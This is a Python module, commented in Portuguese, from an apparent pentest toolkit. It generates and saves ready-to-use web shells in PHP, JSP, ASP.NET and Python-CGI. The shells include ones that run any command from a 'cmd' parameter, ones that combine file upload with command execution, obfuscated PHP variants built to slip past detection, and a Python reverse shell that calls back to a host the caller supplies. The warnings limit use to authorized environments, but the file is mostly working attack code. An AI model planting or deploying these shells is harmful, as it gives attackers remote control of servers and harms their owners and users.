"""Gerador de web shells (PHP, JSP, ASP.NET, Python).

Os geradores devolvem ``dict[str, list[str]]`` (categoria -> shells). O dict
``SHELL_GENERATORS`` mapeia extensão -> função geradora e é consumido por
``run()``, pela web e pelo MCP. Os arquivos vão para ``results/web_shells/<ext>/``.

AVISO: estas web shells servem apenas para testes em ambientes AUTORIZADOS.
"""
from __future__ import annotations

from datetime import datetime
from pathlib import Path
from typing import Callable

from core import console
from core.paths import results_root


def generate_php_shells() -> dict[str, list[str]]:
    """Gera web shells em PHP."""
    basic = [
        """<?php system($_GET['cmd']); ?>""",
        """<?php echo shell_exec($_GET['cmd']); ?>""",
        """<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>""",
    ]

    advanced = [
        """<?php
if (isset($_REQUEST['upload'])) {
    file_put_contents($_REQUEST['upload'], file_get_contents("php://input"));
} elseif (isset($_REQUEST['cmd'])) {
    echo "<pre>".shell_exec($_REQUEST['cmd'])."</pre>";
}
?>""",
        """<?php
session_start();
if (isset($_REQUEST['pass'])) {
    $_SESSION['pass'] = $_REQUEST['pass'];
}
if (isset($_SESSION['pass']) && $_SESSION['pass'] === "secret") {
    if (isset($_REQUEST['cmd'])) {
        echo "<pre>".shell_exec($_REQUEST['cmd'])."</pre>";
    }
} else {
    echo "Access Denied";
}
?>""",
    ]

    obfuscated = [
        """<?php $x=str_rot13('flfgrz');$x($_GET['cmd']);?>""",
        """<?=$_="";$_="'";$_=($_^"<").($_^">;").($_^"/");${'_'.$_}["_"](${'_'.$_}["__"]);?>""",
        """<?php
$func = base64_decode("c3lzdGVt");
$cmd = $_GET['cmd'];
$func($cmd);
?>""",
    ]

    return {"basic": basic, "advanced": advanced, "obfuscated": obfuscated}


def generate_jsp_shells() -> dict[str, list[str]]:
    """Gera web shells em JSP."""
    basic = [
        """<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>""",
        """<%
Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
java.io.InputStream in = p.getInputStream();
int c;
while ((c = in.read()) != -1) {
    out.print((char)c);
}
%>""",
    ]

    advanced = [
        """<%@page import="java.lang.*"%>
<%@page import="java.util.*"%>
<%@page import="java.io.*"%>
<%@page import="java.net.*"%>
<%
String cmd = request.getParameter("cmd");
String output = "";
if(cmd != null) {
    String s = null;
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
    while((s = sI.readLine()) != null) { output += s+"\\n"; }
}
%>
<pre><%=output %></pre>""",
        """<%@page import="java.io.*,java.util.*,java.net.*,java.sql.*,java.text.*"%>
<%!
static String cs(String str) throws Exception {
    return new String(str.getBytes("ISO-8859-1"), "UTF-8");
}
%>
<%
String cmd = request.getParameter("cmd");
String output = "";
if(cmd != null) {
    String[] c = {"/bin/sh", "-c", cmd};
    Process p = Runtime.getRuntime().exec(c);
    BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String s = "";
    while((s = sI.readLine()) != null) { output += s+"\\n"; }
}
%>
<pre><%=output %></pre>""",
    ]

    return {"basic": basic, "advanced": advanced}


def generate_aspx_shells() -> dict[str, list[str]]:
    """Gera web shells em ASP.NET."""
    basic = [
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<% Process.Start(Request["cmd"]); %>""",
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
ProcessStartInfo psi = new ProcessStartInfo();
psi.FileName = "cmd.exe";
psi.Arguments = "/c " + Request["cmd"];
psi.RedirectStandardOutput = true;
psi.UseShellExecute = false;
Process p = Process.Start(psi);
Response.Write(p.StandardOutput.ReadToEnd());
%>""",
    ]

    advanced = [
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    if (Request["cmd"] != null) {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + Request["cmd"];
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
        Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
    }
}
</script>""",
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Net" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    if (Request.Files.Count > 0) {
        HttpPostedFile file = Request.Files[0];
        string fileName = Path.GetFileName(file.FileName);
        string savePath = Server.MapPath("~/") + fileName;
        file.SaveAs(savePath);
        Response.Write("File uploaded: " + fileName);
    }
    if (Request["cmd"] != null) {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + Request["cmd"];
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
    }
}
</script>
<form method="post" enctype="multipart/form-data">
<input type="file" name="file" />
<input type="submit" value="Upload" />
</form>""",
    ]

    return {"basic": basic, "advanced": advanced}


def generate_python_shells() -> dict[str, list[str]]:
    """Gera web shells em Python."""
    basic = [
        """import os
import cgi
print("Content-type: text/html\\n")
form = cgi.FieldStorage()
if "cmd" in form:
    os.system(form["cmd"].value)""",
        """#!/usr/bin/env python
import subprocess
import cgi
print("Content-type: text/html\\n")
form = cgi.FieldStorage()
if "cmd" in form:
    output = subprocess.check_output(form["cmd"].value, shell=True)
    print(output.decode())""",
    ]

    advanced = [
        """#!/usr/bin/env python3
import cgi
import subprocess
import base64

print("Content-type: text/html\\n")

form = cgi.FieldStorage()
if "cmd" in form:
    cmd = base64.b64decode(form["cmd"].value).decode()
    try:
        output = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
        print("<pre>" + output.decode() + "</pre>")
    except subprocess.CalledProcessError as e:
        print("<pre>Error: " + str(e.output.decode()) + "</pre>")""",
        """#!/usr/bin/env python3
import os
import cgi
import subprocess
import base64
import socket

def reverse_shell(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, int(port)))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    p = subprocess.call(["/bin/sh","-i"])

print("Content-type: text/html\\n")
form = cgi.FieldStorage()

if "connect" in form:
    host, port = form["connect"].value.split(":")
    reverse_shell(host, port)
elif "cmd" in form:
    cmd = base64.b64decode(form["cmd"].value).decode()
    output = subprocess.check_output(cmd, shell=True)
    print("<pre>" + output.decode() + "</pre>")""",
    ]

    return {"basic": basic, "advanced": advanced}


# Mapa extensão -> função geradora. Consumido por run(), pela web e pelo MCP.
SHELL_GENERATORS: dict[str, Callable[[], dict[str, list[str]]]] = {
    "php": generate_php_shells,
    "jsp": generate_jsp_shells,
    "aspx": generate_aspx_shells,
    "py": generate_python_shells,
}

# Rótulos amigáveis para o menu interativo.
_SHELL_LABELS: dict[str, str] = {
    "php": "PHP Web Shells",
    "jsp": "JSP Web Shells",
    "aspx": "ASP.NET Web Shells",
    "py": "Python Web Shells",
}


def save_shells(shell_type: str, shells: dict[str, list[str]]) -> Path:
    """Salva as web shells em ``results/web_shells/<ext>/`` e retorna a pasta."""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    base_dir = results_root() / "web_shells" / shell_type
    base_dir.mkdir(parents=True, exist_ok=True)

    for category, shell_list in shells.items():
        for i, shell in enumerate(shell_list, 1):
            filepath = base_dir / f"{category}_shell_{i}.{shell_type}"
            with filepath.open("w", encoding="utf-8") as f:
                f.write(f"# {shell_type.upper()} Web Shell - {category.title()} Versão {i}\n")
                f.write(f"# Gerado em: {timestamp}\n")
                f.write("# Uso: depende do tipo de shell, normalmente via ?cmd=comando\n\n")
                f.write(shell)
            console.success(f"Shell '{category}' {i} salva em: {filepath}")

    return base_dir


def run() -> None:
    """Entrada interativa do gerador de web shells."""
    console.section("Gerador de Web Shells")
    console.info("Gera web shells em PHP, JSP, ASP.NET e Python.")
    console.hint("Os arquivos são salvos em results/web_shells/ para uso posterior.")
    console.warn("Use estas shells apenas em ambientes AUTORIZADOS!")

    keys = list(SHELL_GENERATORS.keys())
    items = [(str(i), _SHELL_LABELS.get(k, k.upper())) for i, k in enumerate(keys, 1)]

    while True:
        choice = console.menu(
            "Tipos de Web Shells Disponíveis",
            items,
            back="0",
            back_label="Voltar ao menu principal",
        )
        if choice == "0":
            break

        key = keys[int(choice) - 1]
        generator = SHELL_GENERATORS[key]
        label = _SHELL_LABELS.get(key, key.upper())
        console.step(f"Gerando {label}...")

        try:
            shells = generator()
            base_dir = save_shells(key, shells)
            total = sum(len(v) for v in shells.values())
            console.success(f"{total} shells geradas em: {base_dir}")
            console.warn("Use estas shells apenas em ambientes AUTORIZADOS!")
        except Exception as exc:  # noqa: BLE001
            console.error(f"Falha ao gerar web shells: {exc}")

        if not console.confirm("Deseja gerar outro tipo?", default=False):
            break

    console.info("Retornando ao menu principal...")
